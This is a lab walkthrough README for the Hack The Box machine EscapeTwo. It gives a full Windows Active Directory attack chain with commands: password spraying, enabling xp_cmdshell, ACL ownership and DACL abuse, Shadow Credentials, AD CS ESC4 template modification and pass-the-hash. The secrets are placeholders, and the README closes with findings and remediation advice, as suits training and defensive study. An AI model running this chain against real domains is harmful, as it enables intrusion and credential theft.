# EscapeTwo — Hack The Box Walkthrough

A walkthrough of the **EscapeTwo** machine on Hack The Box, covering Windows Active Directory reconnaissance, SMB share enumeration, Office document analysis, credential discovery in extracted Excel XML, password spraying, Microsoft SQL Server access, service-configuration credential discovery, WinRM access, BloodHound analysis, Active Directory ACL abuse, Shadow Credentials, and AD CS certificate-template exploitation.

The initial Nmap scan identifies a Windows Server 2022 domain controller in the `sequel.htb` domain. The supplied starting credentials provide access to SMB shares, where two Excel workbooks can be downloaded. Because `.xlsx` files are ZIP archives containing XML, extracting the workbook reveals additional usernames and password material in the underlying XML files.

The discovered account information is used in controlled password-spraying checks against SMB and Microsoft SQL Server. After obtaining SQL access, the walkthrough enables and tests `xp_cmdshell`, enumerates the host, and inspects the SQL Server configuration file. That configuration contains credentials for the SQL service account. Further credential validation provides a WinRM session as `Ryan.Cooper`, allowing retrieval of the user flag.

For privilege escalation, SharpHound data is collected and analysed in BloodHound. The graph identifies a `WriteOwner` relationship from `RYAN@SEQUEL.HTB` to `CA_SVC@SEQUEL.HTB`. The walkthrough changes ownership and then adjusts the target account's discretionary access control list (DACL). With the required rights over `CA_SVC`, a Shadow Credentials attack is performed using Impacket and PyWhisker to add a key credential, obtain a TGT, and retrieve the account's NTLM hash.

The final stage investigates AD CS. Certificate-template permissions reveal an ESC4-style misconfiguration: the `Cert Publishers` group has dangerous rights over a certificate template. The report uses Certipy to back up and modify the template, then requests a certificate and authenticates with the resulting PFX. Certipy retrieves the Administrator NTLM hash, which is used for pass-the-hash authentication through Evil-WinRM to obtain the root flag.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable Hack The Box lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses, usernames, credentials, hashes, tickets, certificates, and flags are lab-specific. Sensitive values visible in the source screenshots are intentionally replaced with placeholders in this README.

## Machine Information

| Property | Details |
|---|---|
| Platform | Hack The Box |
| Machine | EscapeTwo |
| Difficulty | Medium |
| Operating System | Windows Server 2022 |
| Domain | `sequel.htb` |
| Target IP in report | `10.129.82.81` (HTB instance IP; changes per session) |
| Primary Services | DNS, Kerberos, RPC, SMB, LDAP, Microsoft SQL Server, WinRM |
| Initial Access | Supplied starting credentials and SMB |
| Credential Discovery | Excel workbook XML and SQL Server configuration |
| Initial Windows User | `Ryan.Cooper` |
| Domain Privilege Escalation | BloodHound ACL path and Shadow Credentials |
| AD CS Finding | ESC4-style certificate-template permissions |
| Tools | Nmap, SMBMap, Impacket, NetExec, SharpHound, BloodHound, PyWhisker, Certipy |
| Final Technique | Certificate abuse and Pass-the-Hash |
| Final Access | Administrator |

## Scope

The assessment covers network service discovery, local hostname configuration, authenticated SMB enumeration, Excel workbook extraction and XML inspection, credential discovery, controlled password-spraying checks, SQL Server enumeration, `xp_cmdshell` availability, SQL Server configuration review, WinRM access, BloodHound collection and analysis, ownership and DACL modification, Shadow Credentials, AD CS template permission analysis, certificate-template modification, certificate authentication, NTLM hash retrieval, and final administrative access.

## Objectives

- Identify exposed services and the Active Directory domain.
- Configure local hostname resolution for the target.
- Enumerate SMB shares using the supplied starting credentials.
- Download the Excel workbooks from the accessible share.
- Extract the `.xlsx` archives and inspect their XML contents.
- Identify additional usernames and password material.
- Validate discovered credentials against SMB and SQL Server in the lab.
- Establish a SQL Server session and inspect available functionality.
- Enumerate the Windows host and locate the SQL Server configuration file.
- Recover the SQL service account credentials from the configuration.
- Establish a WinRM session as `Ryan.Cooper`.
- Retrieve the user flag.
- Collect and analyse Active Directory relationships with SharpHound and BloodHound.
- Identify the `WriteOwner` relationship to `CA_SVC`.
- Change ownership and adjust the target account DACL.
- Perform a Shadow Credentials attack against `CA_SVC`.
- Obtain a TGT and recover the account's NTLM hash.
- Enumerate AD CS and identify the vulnerable certificate-template permissions.
- Back up and modify the vulnerable template.
- Request and authenticate with a certificate.
- Retrieve the Administrator NTLM hash and obtain the root flag.

## Skills & Tools

`Nmap` · `SMBMap` · `smbclient` · `unzip` · `XML` · `NetExec` · `Impacket mssqlclient` · `Microsoft SQL Server` · `xp_cmdshell` · `PowerShell` · `Evil-WinRM` · `SharpHound` · `BloodHound` · `Impacket owneredit` · `Impacket dacledit` · `PyWhisker` · `Shadow Credentials` · `Certipy` · `AD CS` · `ESC4` · `NTLM` · `Pass-the-Hash`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Configure sequel.htb hostname resolution
        |
        v
Authenticated SMB enumeration with starting credentials
        |
        v
Download Excel workbooks
        |
        v
Extract XLSX archives and inspect XML
        |
        v
Discover additional usernames and passwords
        |
        v
Controlled password spraying against SMB and MSSQL
        |
        v
Connect to Microsoft SQL Server
        |
        v
Enumerate host and SQL Server configuration
        |
        v
Recover SQL service account credentials
        |
        v
WinRM as Ryan.Cooper
        |
        v
Retrieve user.txt
        |
        v
SharpHound collection and BloodHound analysis
        |
        v
Identify WriteOwner edge to CA_SVC
        |
        v
Change ownership and modify DACL
        |
        v
Shadow Credentials via PyWhisker
        |
        v
Obtain TGT and recover CA_SVC NTLM hash
        |
        v
Enumerate AD CS certificate templates
        |
        v
Identify ESC4-style template permissions
        |
        v
Back up and modify certificate template
        |
        v
Request certificate and authenticate with PFX
        |
        v
Retrieve Administrator NTLM hash
        |
        v
Evil-WinRM pass-the-hash as Administrator
        |
        v
Retrieve root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan and service/version detection:

```bash
nmap -p- -T4 -A <TARGET_IP>
```

The scan identifies a Windows Server domain controller and exposes the services used throughout the assessment, including SMB, LDAP, Kerberos, Microsoft SQL Server and WinRM. The domain context is `sequel.htb`.

![EscapeTwo walkthrough evidence 01 — Nmap service and version scan](assets/escapetwo-stage-01.png)

### 2. Configure Local Hostname Resolution

Add the discovered domain controller names to `/etc/hosts`:

```bash
sudo nano /etc/hosts
```

Add an entry using the IP assigned to your current HTB instance:

```text
<TARGET_IP> sequel.htb dc01.sequel.htb dc01
```

Verify name resolution:

```bash
getent hosts sequel.htb dc01.sequel.htb
```

![EscapeTwo walkthrough evidence 02 — Local hosts-file configuration](assets/escapetwo-stage-02.png)

## SMB Enumeration and Workbook Analysis

### 3. Enumerate SMB Shares with the Starting Credentials

Use SMBMap with the starting account details supplied for the lab:

```bash
smbmap -H <TARGET_IP> \
  -u '<STARTING_USERNAME>' \
  -p '<STARTING_PASSWORD>'
```

The report identifies accessible shares, including `Accounting Department`. The share has read access and contains Excel workbooks that are useful for further credential discovery.

![EscapeTwo walkthrough evidence 03 — SMBMap share enumeration](assets/escapetwo-stage-03.png)

### 4. Download the Excel Workbooks

Connect to the accessible share:

```bash
smbclient //<TARGET_IP>/'Accounting Department' \
  -U '<STARTING_USERNAME>'
```

List the files and download the workbooks:

```text
ls
get accounting_2024.xlsx
get accounts.xlsx
```

The downloaded files should be preserved for local analysis. The walkthrough focuses on `accounts.xlsx` because its underlying XML contains additional account information.

![EscapeTwo walkthrough evidence 04 — Downloading the Excel workbooks](assets/escapetwo-stage-04.png)

### 5. Extract the XLSX Archive

An `.xlsx` file is a ZIP archive containing XML documents. Extract the workbook:

```bash
unzip accounts.xlsx -d accounts_extracted
```

The extracted directory contains files such as:

- `xl/workbook.xml`
- `xl/worksheets/sheet1.xml`
- `xl/sharedStrings.xml`
- `xl/styles.xml`

![EscapeTwo walkthrough evidence 05 — Extracting the XLSX archive](assets/escapetwo-stage-05.png)

### 6. Inspect the Workbook XML

Search the extracted XML files for account names and password-related strings:

```bash
grep -RniE 'user|pass|account|credential' accounts_extracted/xl/
```

Review the worksheet and shared-string content:

```bash
less accounts_extracted/xl/sharedStrings.xml
less accounts_extracted/xl/worksheets/sheet1.xml
```

The report identifies additional usernames and password material in the workbook's XML. Treat all recovered values as credentials and keep them out of public documentation.

![EscapeTwo walkthrough evidence 06 — Usernames and password material in workbook XML](assets/escapetwo-stage-06.png)

## Credential Validation

### 7. Perform Controlled SMB Password Validation

The discovered account information is tested against SMB in the lab. The screenshot records the password-spraying results, including unsuccessful attempts and the valid account match.

For an authorised lab, keep the candidate list limited to the credentials recovered from the workbook and avoid excessive attempts that could trigger account lockout.

Example NetExec syntax:

```bash
nxc smb <TARGET_IP> \
  -u users.txt \
  -p passwords.txt \
  --continue-on-success
```

Use only the recovered lab-specific candidates. Do not reuse this technique against systems without explicit permission.

![EscapeTwo walkthrough evidence 07 — SMB credential validation results](assets/escapetwo-stage-07.png)

### 8. Validate Credentials Against Microsoft SQL Server

The report also checks the discovered credentials against SQL Server. The output shows which account combinations are rejected and which credentials permit SQL authentication.

Keep SQL Server validation separate from SMB results because an account may be valid for one service but not another.

![EscapeTwo walkthrough evidence 08 — SQL Server credential validation results](assets/escapetwo-stage-08.png)

## SQL Server Enumeration

### 9. Connect to Microsoft SQL Server

Use Impacket's `mssqlclient.py` with the SQL Server account identified during the previous stage:

```bash
impacket-mssqlclient \
  '<SQL_USERNAME>:<SQL_PASSWORD>@<TARGET_IP>'
```

Review the available client commands:

```text
help
```

The screenshot confirms an interactive SQL Server session.

![EscapeTwo walkthrough evidence 09 — Impacket MSSQL interactive session](assets/escapetwo-stage-09.png)

### 10. Check SQL Server Command Execution

The walkthrough checks whether `xp_cmdshell` is available and attempts a basic identity query:

```sql
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
EXEC xp_cmdshell 'whoami';
```

The report shows the configuration change and command output. This confirms the extent of command execution available through the SQL login in the lab environment.

![EscapeTwo walkthrough evidence 10 — xp_cmdshell configuration and command test](assets/escapetwo-stage-10.png)

### 11. Enumerate the Windows Host

Use the SQL command-execution capability to inspect the host's user directories:

```sql
EXEC xp_cmdshell 'dir C:\Users';
```

The output reveals local profile directories, including `Administrator`, `Public`, `ryan` and `sql_svc`. This provides useful context for the subsequent configuration-file review.

![EscapeTwo walkthrough evidence 11 — Windows user directory enumeration](assets/escapetwo-stage-11.png)

### 12. Inspect the SQL Server Configuration File

The report reviews the SQL Server installation configuration:

```powershell
type C:\SQL2019\ExpressAdv_ENU\SQL2019\Configuration.ini
```

The configuration file contains SQL service account settings and credential material. The report identifies the SQL service identity and its associated password.

This is a sensitive configuration file. Do not copy its recovered password into a public README or repository.

![EscapeTwo walkthrough evidence 12 — SQL Server Configuration.ini credential discovery](assets/escapetwo-stage-12.png)

## Further Credential Validation and Initial Windows Access

### 13. Validate the Recovered Service Credentials

The recovered SQL service credentials are tested against the available Windows services. The source screenshots show the SMB and WinRM validation attempts and their outcomes.

Keep the account names and passwords from the workbook and configuration file in a private lab credential store. Use placeholders in shared notes.

![EscapeTwo walkthrough evidence 13 — SMB and WinRM credential validation](assets/escapetwo-stage-13.png)

![EscapeTwo walkthrough evidence 14 — Additional SMB credential validation output](assets/escapetwo-stage-14.png)

![EscapeTwo walkthrough evidence 15 — WinRM credential validation output](assets/escapetwo-stage-15.png)

![EscapeTwo walkthrough evidence 16 — Successful credential validation](assets/escapetwo-stage-16.png)

### 14. Establish a WinRM Session as Ryan Cooper

Use the validated credentials to connect through Evil-WinRM:

```bash
evil-winrm -i <TARGET_IP> \
  -u 'ryan' \
  -p '<RYAN_PASSWORD>'
```

Verify the current identity:

```powershell
whoami
```

The report confirms a session in the `sequel.htb` domain as Ryan.

![EscapeTwo walkthrough evidence 17 — Evil-WinRM session as Ryan](assets/escapetwo-stage-17.png)

### 15. Retrieve the User Flag

Navigate to the user's Desktop and retrieve the flag:

```powershell
cd C:\Users\ryan\Desktop
dir
type user.txt
```

The screenshot confirms successful retrieval of `user.txt`. The flag value is not repeated in this README.

![EscapeTwo walkthrough evidence 18 — User flag retrieval](assets/escapetwo-stage-18.png)

## Active Directory Enumeration

### 16. Collect Domain Data with SharpHound

Upload `SharpHound.exe` to the target and run a collection suitable for the lab:

```powershell
.\SharpHound.exe -c All
```

Download the resulting BloodHound collection archive to the attacking machine and import it into BloodHound.

The screenshot shows the tool being uploaded and executed. Collection output should be treated as sensitive because it can reveal domain users, groups, permissions and relationships.

![EscapeTwo walkthrough evidence 19 — SharpHound upload and collection](assets/escapetwo-stage-19.png)

### 17. Analyse the BloodHound Relationship

Review the collected graph in BloodHound. The report identifies a `WriteOwner` relationship from:

- `RYAN@SEQUEL.HTB`
- to `CA_SVC@SEQUEL.HTB`

`WriteOwner` allows the principal to change the owner of the target object. An object owner can generally modify its DACL, which can then be used to grant additional rights.

![EscapeTwo walkthrough evidence 20 — BloodHound WriteOwner relationship](assets/escapetwo-stage-20.png)

### 18. Understand the WriteOwner Finding

The BloodHound help panel explains why the edge is significant: Ryan can modify the owner of `CA_SVC`. Changing ownership can create a path to modify the object's security descriptor and grant the rights needed for the next step.

This is an Active Directory access-control issue rather than a password weakness.

![EscapeTwo walkthrough evidence 21 — BloodHound WriteOwner explanation](assets/escapetwo-stage-21.png)

## Shadow Credentials

### 19. Change Ownership of CA_SVC

Use Impacket `owneredit.py` to change the owner of the target account to the current user:

```bash
impacket-owneredit \
  -action write \
  -new-owner 'ryan' \
  -target 'CA_SVC' \
  'sequel.htb/ryan:<RYAN_PASSWORD>'
```

The report records the ownership change. If the command reports a quoting or escaping issue, verify the exact account name, domain and argument syntax for the installed Impacket version.

![EscapeTwo walkthrough evidence 22 — Changing CA_SVC ownership](assets/escapetwo-stage-22.png)

### 20. Grant the Required DACL Rights

After changing ownership, modify the target account's DACL to grant the current user the required control over `CA_SVC`:

```bash
impacket-dacledit \
  -action write \
  -rights FullControl \
  -principal 'ryan' \
  -target 'CA_SVC' \
  'sequel.htb/ryan:<RYAN_PASSWORD>'
```

The screenshot shows the DACL backup and the permission modification. The exact principal and target names should match the objects identified in BloodHound.

![EscapeTwo walkthrough evidence 23 — DACL modification for CA_SVC](assets/escapetwo-stage-23.png)

### 21. Verify the Ownership and Permission Changes

Review the command output to confirm that the target object's owner and DACL have been updated. These changes provide the access required to modify the account's key credentials.

![EscapeTwo walkthrough evidence 24 — Verifying the CA_SVC access-control changes](assets/escapetwo-stage-24.png)

### 22. Perform the Shadow Credentials Attack with PyWhisker

Use PyWhisker to add a key credential to the `CA_SVC` account:

```bash
python3 pywhisker.py \
  -d 'sequel.htb' \
  -u 'ryan' \
  -p '<RYAN_PASSWORD>' \
  --target 'CA_SVC' \
  --action add
```

The report shows the key credential being created and associated with the target account. The resulting certificate/private-key material is sensitive and should be stored securely.

![EscapeTwo walkthrough evidence 25 — PyWhisker Shadow Credentials operation](assets/escapetwo-stage-25.png)

### 23. Obtain a TGT and Retrieve the CA_SVC NTLM Hash

Use the generated certificate material to request a Kerberos TGT, then use the ticket to retrieve the account's NTLM hash:

```bash
gettgtpkinit.py \
  -cert-pfx '<CERTIFICATE_PFX>' \
  -pfx-pass '<PFX_PASSWORD>' \
  'sequel.htb/CA_SVC' \
  ca_svc.ccache
```

Set the ticket cache and request the NTLM hash using the corresponding Impacket tooling:

```bash
export KRB5CCNAME=ca_svc.ccache
getnthash.py -key '<AS_REP_ENCRYPTION_KEY>' 'sequel.htb/CA_SVC'
```

The report records successful ticket acquisition and hash retrieval. Do not publish the TGT, private key, certificate password or recovered NTLM hash.

![EscapeTwo walkthrough evidence 26 — Kerberos ticket and CA_SVC hash retrieval](assets/escapetwo-stage-26.png)

## AD CS Enumeration and Certificate-Template Abuse

### 24. Enumerate Active Directory Certificate Services

Use Certipy to enumerate the certificate authority and available templates:

```bash
certipy find \
  -u 'CA_SVC@sequel.htb' \
  -hashes ':<CA_SVC_NTLM_HASH>' \
  -dc-ip <TARGET_IP> \
  -stdout
```

Review the certificate authority, template configuration, enrolment permissions and object-control permissions.

![EscapeTwo walkthrough evidence 27 — Certipy AD CS enumeration](assets/escapetwo-stage-27.png)

### 25. Review Certificate Template Configuration

The report identifies the `DunderMifflinAuthentication` template and inspects its configuration. The following properties are especially important:

- Whether the template is enabled.
- Which principals can enrol.
- Whether the template permits client authentication.
- Which principals have write or ownership rights over the template.
- Whether the template's security descriptor can be modified by a low-privileged principal.

![EscapeTwo walkthrough evidence 28 — Certificate template enumeration](assets/escapetwo-stage-28.png)

![EscapeTwo walkthrough evidence 29 — DunderMifflinAuthentication template details](assets/escapetwo-stage-29.png)

### 26. Identify the ESC4-Style Misconfiguration

The report identifies dangerous permissions held by `SEQUEL.HTB\Cert Publishers` over the certificate template. These permissions create an ESC4-style path because a principal with sufficient control over a template can alter its configuration to make it exploitable.

The screenshot shows the template permissions and the vulnerability finding. This is a separate issue from the earlier Shadow Credentials attack against `CA_SVC`.

![EscapeTwo walkthrough evidence 30 — Certificate template permissions](assets/escapetwo-stage-30.png)

![EscapeTwo walkthrough evidence 31 — ESC4 vulnerability finding](assets/escapetwo-stage-31.png)

### 27. Back Up and Modify the Certificate Template

Use Certipy to back up the original template configuration before modifying it:

```bash
certipy template \
  -u 'CA_SVC@sequel.htb' \
  -hashes ':<CA_SVC_NTLM_HASH>' \
  -template 'DunderMifflinAuthentication' \
  -save-old
```

The report then modifies the template to permit the certificate request path used in the lab. Preserve the original configuration and restore it after the assessment.

![EscapeTwo walkthrough evidence 32 — Certipy template backup and modification](assets/escapetwo-stage-32.png)

### 28. Authenticate with the Issued Certificate

Use the generated PFX file to authenticate with Certipy and retrieve the Administrator NTLM hash:

```bash
certipy auth \
  -pfx administrator.pfx \
  -dc-ip <TARGET_IP>
```

The report shows Certipy successfully obtaining the Administrator hash. The hash and certificate material are deliberately omitted from this README.

![EscapeTwo walkthrough evidence 33 — Certipy certificate authentication and Administrator hash](assets/escapetwo-stage-33.png)

## Administrator Access

### 29. Establish the Final Administrator Session

Use the recovered Administrator NTLM hash for pass-the-hash authentication through Evil-WinRM:

```bash
evil-winrm -i <TARGET_IP> \
  -u 'Administrator' \
  -H '<ADMINISTRATOR_NTLM_HASH>'
```

Verify the identity:

```powershell
whoami
```

The screenshot confirms a successful Administrator session.

![EscapeTwo walkthrough evidence 34 — Administrator Evil-WinRM session and root flag](assets/escapetwo-stage-34.png)

### 30. Retrieve the Root Flag

Navigate to the Administrator Desktop:

```powershell
cd C:\Users\Administrator\Desktop
dir
type root.txt
```

The final screenshot confirms the presence and retrieval of `root.txt`. The flag value is not repeated in this README.

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Sensitive credentials in Excel workbook XML | High | Exposes additional account credentials to users with share access |
| Password reuse or weak credential separation | High | Allows discovered credentials to be validated across SMB, SQL and WinRM |
| SQL Server command execution enabled | High | Provides operating-system command execution through the database service |
| SQL service credentials stored in configuration file | Critical | Exposes a reusable service account credential |
| `WriteOwner` relationship over CA_SVC | High | Allows ownership takeover and subsequent DACL modification |
| Excessive DACL rights over CA_SVC | Critical | Enables modification of the account's key credentials |
| Shadow Credentials attack path | Critical | Enables certificate-based authentication and NTLM hash retrieval |
| Dangerous AD CS template permissions (ESC4) | Critical | Allows template modification and privileged certificate issuance |
| Administrator NTLM hash recovered | Critical | Enables pass-the-hash authentication |
| Administrator access obtained | Critical | Demonstrates full compromise of the host |

## Remediation Recommendations

- Restrict access to accounting and other SMB shares to users with a business need.
- Do not store credentials in Excel workbooks, hidden worksheets, shared strings or document XML.
- Rotate all credentials exposed through workbooks and configuration files.
- Enforce unique passwords and prevent password reuse across SMB, SQL Server and WinRM.
- Monitor password-spraying activity and configure sensible account lockout and detection policies.
- Restrict SQL Server authentication and remove unnecessary SQL logins.
- Disable `xp_cmdshell` unless there is a documented operational requirement.
- Avoid storing service-account passwords in SQL Server configuration files.
- Use group Managed Service Accounts or a dedicated secrets manager for service identities.
- Review SQL Server service-account privileges and apply least privilege.
- Restrict WinRM to approved administrative hosts and accounts.
- Regularly collect and review BloodHound data to identify dangerous ACL relationships.
- Remove unnecessary `WriteOwner`, `WriteDACL`, `GenericAll` and other excessive rights from privileged AD objects.
- Protect certificate-service accounts and restrict who can modify their security descriptors.
- Monitor changes to `msDS-KeyCredentialLink` and investigate unexpected key credential additions.
- Remove unnecessary Shadow Credentials and revoke associated certificates where appropriate.
- Audit AD CS templates for ESC1–ESC4 and other dangerous configurations.
- Restrict certificate-template ownership and write permissions to tightly controlled administrative groups.
- Avoid granting `Cert Publishers` broad template modification rights unless required.
- Back up templates before authorised changes and restore secure configurations after remediation.
- Monitor certificate requests for unusual identities and privileged account UPNs.
- Protect PFX files, private keys, Kerberos tickets and NTLM hashes as authentication secrets.
- Reduce NTLM use where possible and deploy protections against pass-the-hash.
- Rotate privileged credentials and review Administrator account exposure after remediation.

## References

- [Hack The Box](https://www.hackthebox.com/)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [SMBMap](https://github.com/ShawnDEvans/smbmap)
- [Impacket](https://github.com/fortra/impacket)
- [NetExec](https://github.com/Pennyw0rth/NetExec)
- [BloodHound](https://github.com/SpecterOps/BloodHound)
- [SharpHound](https://github.com/SpecterOps/SharpHound)
- [PyWhisker](https://github.com/ShutdownRepo/pywhisker)
- [Certipy](https://github.com/ly4k/Certipy)
- [Microsoft — Active Directory Security](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/)
- [SpecterOps — Certified Pre-Owned: AD CS](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)
- [MITRE ATT&CK — Steal or Forge Authentication Certificates](https://attack.mitre.org/techniques/T1649/)

---

*All 34 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and preserve their original DOCX order: Nmap scan; local hostname configuration; SMBMap results; SMB workbook download; XLSX extraction; workbook XML credential discovery; SMB password validation; SQL Server credential validation; Impacket MSSQL session; xp_cmdshell configuration and command test; Windows user-directory enumeration; SQL Server configuration-file credentials; subsequent credential validation outputs; WinRM session as Ryan; user flag; SharpHound collection; BloodHound WriteOwner relationship; WriteOwner explanation; CA_SVC ownership and DACL changes; Shadow Credentials operation; Kerberos ticket and CA_SVC hash retrieval; Certipy AD CS enumeration; certificate-template details; ESC4 permission evidence; template backup/modification; certificate authentication and Administrator hash retrieval; and final Administrator session/root flag. Sensitive credentials, hashes, tickets and certificate values shown in the source screenshots are not reproduced in this README. Replace the target IP and lab-specific values with those for your current HTB instance.*
